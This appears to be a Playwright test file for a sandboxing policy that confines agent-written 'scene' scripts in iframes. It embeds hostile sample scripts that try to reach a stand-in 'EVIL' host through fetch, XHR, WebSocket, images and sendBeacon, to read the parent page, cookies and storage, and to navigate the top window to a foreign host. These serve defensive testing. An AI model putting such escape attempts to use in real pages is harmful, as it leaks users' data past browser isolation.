import { createServer, type RequestListener, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { expect, test } from "@playwright/test";
import { runtime } from "./journeys/hub-double-runtime";
import { sceneCsp, sceneWrapperCsp } from "./journeys/scene-csp";

// cas-0625: a theme's scene is agent-written script. Served under the scene
// policy it can draw, but it reaches no network, no storage, no parent page
// and no other window. The same script served without the policy reaches the
// network, which shows the attempts are real.

test("the scene policy is the pinned string", () => {
  expect(sceneCsp(runtime.visualPageCsp, "https://controller.example")).toBe(
    "sandbox allow-scripts; script-src 'unsafe-inline'; default-src 'none'; img-src data:; media-src data:; style-src 'unsafe-inline'; font-src data:; base-uri 'none'; form-action 'none'; frame-ancestors https://controller.example",
  );
});

const HOSTILE_SCENE = (evil: string) => `<!doctype html><meta charset="utf-8"><canvas id="c" width="4" height="4"></canvas>
<script>
const EVIL = ${JSON.stringify(evil)};
const slow = () => new Promise((_, reject) => setTimeout(() => reject(new Error("no answer")), 1500));
const attempts = {
  fetch: () => fetch(EVIL + "/fetch", { mode: "no-cors" }),
  xhr: () => new Promise((done, fail) => { const x = new XMLHttpRequest(); x.open("GET", EVIL + "/xhr"); x.onload = done; x.onerror = fail; x.send(); }),
  socket: () => new Promise((done, fail) => { const s = new WebSocket(EVIL.replace("http", "ws") + "/socket"); s.onopen = done; s.onerror = fail; }),
  worker: () => new Promise((done, fail) => { const w = new Worker(URL.createObjectURL(new Blob(["postMessage(1)"]))); w.onmessage = done; w.onerror = fail; }),
  image: () => new Promise((done, fail) => { const i = new Image(); i.onload = done; i.onerror = fail; i.src = EVIL + "/image.png"; }),
  parentPage: () => { void parent.document.title; },
  parentLocation: () => { void parent.location.href; },
  storage: () => { void localStorage.length; },
  cookie: () => { void document.cookie; },
  popup: () => { if (!window.open(EVIL + "/popup", "_blank")) throw new Error("no window"); },
};
(async () => {
  const results = {};
  for (const [name, attempt] of Object.entries(attempts)) {
    try { await Promise.race([attempt(), slow()]); results[name] = "reached"; } catch { results[name] = "blocked"; }
  }
  // These return as if they worked; only the unrelated host's log says whether they did.
  navigator.sendBeacon(EVIL + "/beacon", "x");
  try { top.location.href = EVIL + "/top"; } catch {}
  const ctx = document.getElementById("c").getContext("2d");
  ctx.fillStyle = "#7FA6C8"; ctx.fillRect(0, 0, 4, 4);
  const drew = ctx.getImageData(0, 0, 1, 1).data[3] > 0;
  const dataImage = await new Promise((done) => {
    const i = new Image(); i.onload = () => done("loaded"); i.onerror = () => done("blocked");
    i.src = "data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7";
  });
  parent.postMessage({ scene: "report", results, drew, dataImage, origin: self.origin }, "*");
})();
</script>`;

async function listen(server: Server) {
  await new Promise<void>((done) => server.listen(0, "127.0.0.1", done));
  return `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
}

/** Chromium may hold a speculative socket that never sends a request; Node counts it as busy until headersTimeout (60s), so close() alone can hang. */
function stop(server: Server) {
  server.closeAllConnections();
  return new Promise((done) => server.close(done));
}

/** Controller page framing the hostile scene, a hub serving it, and an unrelated host that logs every hit. */
async function frame(policy: boolean) {
  const hits: string[] = [];
  const evil = createServer((request, response) => {
    hits.push(`${request.method} ${request.url}`);
    response.writeHead(200, { "access-control-allow-origin": "*", "content-type": "image/gif" }).end();
  });
  evil.on("upgrade", (request, socket) => { hits.push(`UPGRADE ${request.url}`); socket.destroy(); });
  const evilOrigin = await listen(evil);
  const controller = createServer((_, response) => {
    response.writeHead(200, { "content-type": "text/html" }).end(
      `<!doctype html><iframe id="f" src="${hub.url}/scene"></iframe><script>
        window.reports = [];
        addEventListener("message", (event) => { if (event.source === f.contentWindow) reports.push(event.data); });
      </script>`);
  });
  const controllerOrigin = await listen(controller);
  const hub = { url: "" };
  const hubServer = createServer((_, response) => {
    response.writeHead(200, {
      "content-type": "text/html; charset=utf-8",
      ...(policy ? { "content-security-policy": sceneCsp(runtime.visualPageCsp, controllerOrigin) } : {}),
    }).end(HOSTILE_SCENE(evilOrigin));
  });
  hub.url = await listen(hubServer);
  return {
    hits,
    controllerOrigin,
    close: () => Promise.all([evil, controller, hubServer].map(stop)),
  };
}

test("under the scene policy a hostile scene draws and reaches nothing", async ({ page }) => {
  const fixture = await frame(true);
  const opened: string[] = [];
  page.context().on("page", (popup) => opened.push(popup.url()));
  try {
    await page.goto(fixture.controllerOrigin);
    await page.waitForFunction(() => (window as unknown as { reports: unknown[] }).reports.length > 0, undefined, { timeout: 30_000 });
    const [report] = await page.evaluate(() => (window as unknown as { reports: unknown[] }).reports);
    expect(report).toEqual({
      scene: "report",
      results: {
        fetch: "blocked", xhr: "blocked", socket: "blocked", worker: "blocked", image: "blocked",
        parentPage: "blocked", parentLocation: "blocked", storage: "blocked", cookie: "blocked", popup: "blocked",
      },
      drew: true,
      dataImage: "loaded",
      origin: "null",
    });
    await page.waitForTimeout(500);
    expect(fixture.hits, "the unrelated host heard nothing, including the top-navigation attempt").toEqual([]);
    expect(page.url()).toBe(`${fixture.controllerOrigin}/`);
    expect(opened).toEqual([]);
  } finally {
    await fixture.close();
  }
});

test("the same scene without the policy reaches the network", async ({ page }) => {
  const fixture = await frame(false);
  try {
    await page.goto(fixture.controllerOrigin);
    await page.waitForFunction(() => (window as unknown as { reports: unknown[] }).reports.length > 0 || location.pathname === "/top", undefined, { timeout: 30_000 }).catch(() => undefined);
    await expect.poll(() => fixture.hits).toEqual(expect.arrayContaining(["GET /fetch", "GET /xhr", "GET /image.png"]));
  } finally {
    await fixture.close();
  }
});

/** Static production wrapper bytes, real HTTP headers and the full ancestor chain. */
async function wrappedScene(containment: "path" | "origin" | "none", attack: string, local = false) {
  const hits: string[] = [];
  let controllerOrigin = "", hubOrigin = "";
  const receive: RequestListener = (request, response) => {
    hits.push(request.url!);
    response.writeHead(200, { "content-type": "text/html" }).end(`<!doctype html><script>
      addEventListener("message", event => {
        fetch("/seen/" + event.data.scene);
        const port = event.ports[0];
        if (port) {
          port.onmessage = ({data}) => fetch("/seen/" + data.scene);
          port.postMessage({scene:"pong",frames:60,work:0});
          port.start();
        }
      });</script>`);
  };
  const receiver = createServer(receive);
  const foreignOrigin = await listen(receiver);
  const controllerHtml = () => `<!doctype html><iframe id="f" sandbox="allow-scripts allow-same-origin" src="${hubOrigin}/v1/scenes/t/id/wrapper"></iframe><script>
    window.reports = [];
    f.onload = () => {
      const channel = new MessageChannel();
      channel.port1.onmessage = event => reports.push(event.data);
      f.contentWindow.postMessage({scene:"hello",version:1}, ${JSON.stringify(hubOrigin)}, [channel.port2]);
      channel.port1.postMessage({scene:"signal",version:1,type:"merge-landed"});
    };
  </script>`;
  const controller = createServer((_, response) => response.writeHead(200, { "content-type": "text/html" }).end(controllerHtml()));
  if (!local) controllerOrigin = await listen(controller);
  const script = containment === "path" ? runtime.sceneWrapperScript : runtime.sceneWrapperScript.replace('policy.content = "frame-src " + sceneUrl.href;', 'policy.content = "frame-src *";');
  const wrapper = runtime.sceneWrapperTemplate.replace("{bootstrap}", script);
  const hub = createServer((request, response) => {
    if (request.url === "/" && local) return void response.writeHead(200, { "content-type": "text/html" }).end(controllerHtml());
    if (request.url === "/v1/scenes/t/id/wrapper" && request.headers["sec-fetch-dest"] === "iframe") {
      const policy = sceneWrapperCsp(controllerOrigin, runtime.hash(script));
      return void response.writeHead(200, { "content-type": "text/html", "content-security-policy": containment !== "none" ? policy : policy.replace("frame-src 'self'", "frame-src *") }).end(wrapper);
    }
    if (request.url === "/v1/scenes/other/id/scene" || request.url?.startsWith("/seen/")) return void receive(request, response);
    if (request.url === "/v1/scenes/t/id/scene") return void response.writeHead(200, {
      "content-type": "text/html", "content-security-policy": sceneCsp(runtime.visualPageCsp, `${controllerOrigin} 'self'`),
    }).end(attack.replaceAll("FOREIGN", foreignOrigin).replaceAll("HUB", hubOrigin));
    response.writeHead(404, { "content-type": "application/json" }).end('{"error":"not_found"}');
  });
  hubOrigin = await listen(hub);
  if (local) controllerOrigin = hubOrigin;
  const foreign = createServer((_, response) => response.writeHead(200, { "content-type": "text/html" }).end(controllerHtml()));
  const foreignController = await listen(foreign);
  return { hits, controllerOrigin, hubOrigin, foreignController, wrapper, close: () => Promise.all([receiver, hub, foreign, ...(!local ? [controller] : [])].map(stop)) };
}

test("the static wrapper confines an opaque scene and refuses parent, top, foreign ancestors and direct loads", async ({ page }) => {
  for (const local of [false, true]) {
    const fixture = await wrappedScene("path", `<!doctype html><p id="scene">Scene</p><script>
      let parentBlocked = false, topBlocked = false, readBlocked = false;
      try { parent.location.href = "FOREIGN/parent"; } catch { parentBlocked = true; }
      try { top.location.href = "FOREIGN/top"; } catch { topBlocked = true; }
      try { void parent.document.body; } catch { readBlocked = true; }
      addEventListener("message", event => event.ports[0]?.postMessage({parentBlocked,topBlocked,readBlocked,origin:self.origin}));
    </script>`, local);
    try {
      await page.goto(fixture.controllerOrigin);
      await expect.poll(() => page.evaluate(() => (window as unknown as { reports: unknown[] }).reports)).toEqual([{ parentBlocked: true, topBlocked: true, readBlocked: true, origin: "null" }]);
      await expect(page.frameLocator("#f").locator("iframe")).toHaveAttribute("sandbox", "allow-scripts");
      await expect(page.frameLocator("#f").frameLocator("iframe").locator("#scene")).toHaveText("Scene");
      expect(fixture.hits).toEqual([]);
      const wrapper = page.frames().find(frame => frame.url().endsWith("/wrapper"))!;
      expect(await wrapper.locator('meta[http-equiv="Content-Security-Policy"]').getAttribute("content")).toBe(`frame-src ${fixture.hubOrigin}/v1/scenes/t/id/scene`);
      await page.goto(fixture.foreignController);
      await expect(page.frameLocator("#f").locator("iframe")).toHaveCount(0);
      expect((await page.goto(`${fixture.hubOrigin}/v1/scenes/t/id/wrapper`))!.status()).toBe(404);
    } finally { await fixture.close(); }
  }
});

test("the wrapper blocks foreign and same-origin navigation before hello or signals, while removing containment admits navigation", async ({ page }) => {
  for (const destination of ["FOREIGN/destination", "HUB/v1/scenes/other/id/scene"]) {
    // For the same-origin control, remove only the exact-path meta pin:
    // the HTTP frame-src 'self' policy remains in force in both runs.
    for (const containment of ["path", destination.startsWith("HUB") ? "origin" : "none"] as const) {
      const fixture = await wrappedScene(containment, `<!doctype html><script>addEventListener("load", () => { location.href = "${destination}"; });</script>`);
      try {
        await page.goto(fixture.controllerOrigin);
        if (containment === "path") {
          await expect(page.frameLocator("#f").locator("iframe")).toHaveCount(0);
          expect(fixture.hits, "navigation was refused before reaching either receiver").toEqual([]);
          expect(await page.evaluate(() => (window as unknown as { reports: unknown[] }).reports)).toEqual([]);
        } else {
          const path = destination.startsWith("HUB") ? "/v1/scenes/other/id/scene" : "/destination";
          // This sabotages navigation containment only. The wrapper's one-shot
          // document port and second-load removal still protect message delivery.
          await expect.poll(() => fixture.hits).toContain(path);
        }
      } finally { await fixture.close(); }
    }
  }
});
